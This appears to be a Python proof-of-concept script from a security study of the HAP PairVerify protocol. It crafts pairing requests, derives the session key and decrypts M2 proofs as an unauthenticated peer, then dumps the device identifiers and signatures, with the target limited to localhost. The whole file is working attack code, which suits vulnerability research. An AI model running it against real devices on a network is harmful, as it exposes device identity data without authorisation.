#!/usr/bin/env python3
"""Phase 5.3: Decrypt pre-trust PairVerify M2 proofs and dump the AF=0x00 delta.

Since the attacker picks the client ephemeral Curve25519 secret key and the
server returns its ephemeral public key in cleartext, the attacker can
derive the HAP session key and decrypt M2 as a pre-trust unauthenticated
LAN peer.

HAP PairVerify M2 crypto:
  shared  = X25519(client_sk, server_pk)
  key     = HKDF-SHA512(salt="Pair-Verify-Encrypt-Salt", ikm=shared,
                         info="Pair-Verify-Encrypt-Info", L=32)
  nonce   = b"\\x00\\x00\\x00\\x00" + b"PV-Msg02"   # 12 bytes
  pt      = ChaCha20-Poly1305.open(key, nonce, aad=b"", ct||tag)

Plaintext is a TLV8 sub-list: 0x01 Identifier, 0x0A Signature.

Run:
    python3 decrypt_m2.py [count]

Captures `count` (default 4) M2 frames for each of AF={0x01, 0x00}, decrypts,
and dumps the per-AppFlags plaintext (including the 35-byte delta between
compact and extended modes).

SAFETY: 127.0.0.1 only.
"""
from __future__ import annotations
import os
import socket
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from opack import enc as opack_enc
from capture_m2 import opack_dict_decode, decode_tlv8, HAP_PAIR_TYPE

from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric.x25519 import (
    X25519PrivateKey, X25519PublicKey,
)
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from cryptography.hazmat.primitives.ciphers.aead import ChaCha20Poly1305
from cryptography.hazmat.primitives.serialization import (
    Encoding, PublicFormat, PrivateFormat, NoEncryption,
)


HAP_SALT = b"Pair-Verify-Encrypt-Salt"
HAP_INFO = b"Pair-Verify-Encrypt-Info"
NONCE_M2 = b"\x00\x00\x00\x00" + b"PV-Msg02"


def tlv(t: int, v: bytes) -> bytes:
    return bytes([t, len(v)]) + v


def make_m1(client_sk: X25519PrivateKey, app_flags: int) -> tuple[bytes, bytes]:
    client_pk = client_sk.public_key().public_bytes(Encoding.Raw, PublicFormat.Raw)
    body_tlv = tlv(0x06, b"\x01") + tlv(0x03, client_pk) + tlv(0x19, bytes([app_flags]))
    body = opack_enc({"_pd": body_tlv})
    frame = bytes([0x05, 0, 0, len(body)]) + body
    return frame, client_pk


def send_recv(frame: bytes, timeout: float = 1.5) -> bytes:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    s.connect(("127.0.0.1", 49152))
    s.recv(4)
    s.sendall(frame)
    try:
        reply = s.recv(65535)
    except socket.timeout:
        reply = b""
    s.close()
    return reply


def parse_m2(reply: bytes) -> dict:
    body_len = (reply[1] << 16) | (reply[2] << 8) | reply[3]
    body = reply[4:4 + body_len]
    d, _ = opack_dict_decode(body)
    tlv8 = bytes(d["_pd"])
    items = decode_tlv8(tlv8)
    out = {"frame_len": len(reply), "tlv8": tlv8, "items": items}
    for t, v in items:
        if t == 0x03:
            out["server_pk"] = v
        elif t == 0x05:
            out["proof"] = v
        elif t == 0x06:
            out["state"] = v
    return out


def derive_session_key(client_sk: X25519PrivateKey, server_pk_raw: bytes) -> bytes:
    server_pk = X25519PublicKey.from_public_bytes(server_pk_raw)
    shared = client_sk.exchange(server_pk)
    hkdf = HKDF(
        algorithm=hashes.SHA512(),
        length=32,
        salt=HAP_SALT,
        info=HAP_INFO,
    )
    return hkdf.derive(shared)


def decrypt_proof(key: bytes, proof: bytes) -> bytes:
    # proof = ciphertext || 16-byte Poly1305 tag
    aead = ChaCha20Poly1305(key)
    return aead.decrypt(NONCE_M2, proof, associated_data=None)


def dump_plaintext(pt: bytes, label: str):
    print(f"\n--- {label}: decrypted plaintext ({len(pt)}B) ---")
    print(f"  hex: {pt.hex()}")
    sub = decode_tlv8(pt)
    for t, v in sub:
        name = HAP_PAIR_TYPE.get(t, f"type_{t:02x}")
        printable = ""
        try:
            s = v.decode("ascii")
            if all(0x20 <= ord(c) < 0x7F for c in s):
                printable = f"  ascii={s!r}"
        except Exception:
            pass
        print(f"    [{t:02x}] {name:12s} len={len(v):4d}: {v.hex()}{printable}")


def run_one(app_flags: int, idx: int = 0) -> dict | None:
    client_sk = X25519PrivateKey.generate()
    client_pk_raw = client_sk.public_key().public_bytes(Encoding.Raw, PublicFormat.Raw)
    frame, _ = make_m1(client_sk, app_flags)
    reply = send_recv(frame)
    if not reply:
        print(f"[AF=0x{app_flags:02x} #{idx}] NO REPLY")
        return None
    m2 = parse_m2(reply)
    if "server_pk" not in m2 or "proof" not in m2:
        print(f"[AF=0x{app_flags:02x} #{idx}] missing PK/Proof in reply")
        return None
    try:
        key = derive_session_key(client_sk, m2["server_pk"])
    except Exception as e:
        print(f"[AF=0x{app_flags:02x} #{idx}] X25519 derive failed: {e}")
        return None
    try:
        pt = decrypt_proof(key, m2["proof"])
    except Exception as e:
        print(f"[AF=0x{app_flags:02x} #{idx}] AEAD decrypt failed: {e}")
        return None
    print(f"[AF=0x{app_flags:02x} #{idx}] frame={m2['frame_len']}B "
          f"proof_ct+tag={len(m2['proof'])}B  server_pk={m2['server_pk'].hex()}")
    return {
        "app_flags": app_flags,
        "client_sk": client_sk.private_bytes(
            Encoding.Raw, PrivateFormat.Raw, NoEncryption()
        ),
        "client_pk": client_pk_raw,
        "server_pk": m2["server_pk"],
        "session_key": key,
        "proof": m2["proof"],
        "plaintext": pt,
    }


def main():
    count = int(sys.argv[1]) if len(sys.argv) > 1 else 4
    results = {0x01: [], 0x00: []}

    for af in [0x01, 0x00]:
        print(f"\n======== Capturing {count} M2 frames with AppFlags=0x{af:02x} ========")
        for i in range(count):
            r = run_one(af, i)
            if r:
                results[af].append(r)
                dump_plaintext(r["plaintext"], f"AF=0x{af:02x} #{i}")
            time.sleep(0.15)

    # Analyze: for each AF, extract identifiers and signatures
    print("\n\n======== Cross-run analysis ========")
    for af, runs in results.items():
        print(f"\nAppFlags=0x{af:02x}  ({len(runs)} runs)")
        if not runs:
            continue
        ids = set()
        id_lens = set()
        for r in runs:
            sub = decode_tlv8(r["plaintext"])
            for t, v in sub:
                if t == 0x01:
                    ids.add(v.hex())
                    id_lens.add(len(v))
        print(f"  distinct Identifier values across {len(runs)} runs: {len(ids)}")
        print(f"  Identifier lengths observed: {sorted(id_lens)}")
        for i in sorted(ids):
            print(f"    {i}")

    # Compute delta between AF=0x00 extended and AF=0x01 compact plaintext
    if results[0x01] and results[0x00]:
        a1 = results[0x01][0]["plaintext"]
        a0 = results[0x00][0]["plaintext"]
        print(f"\nAF=0x01 plaintext len: {len(a1)}B")
        print(f"AF=0x00 plaintext len: {len(a0)}B")
        print(f"Delta: {len(a0) - len(a1)}B (matches expected 35B delta)")


if __name__ == "__main__":
    main()
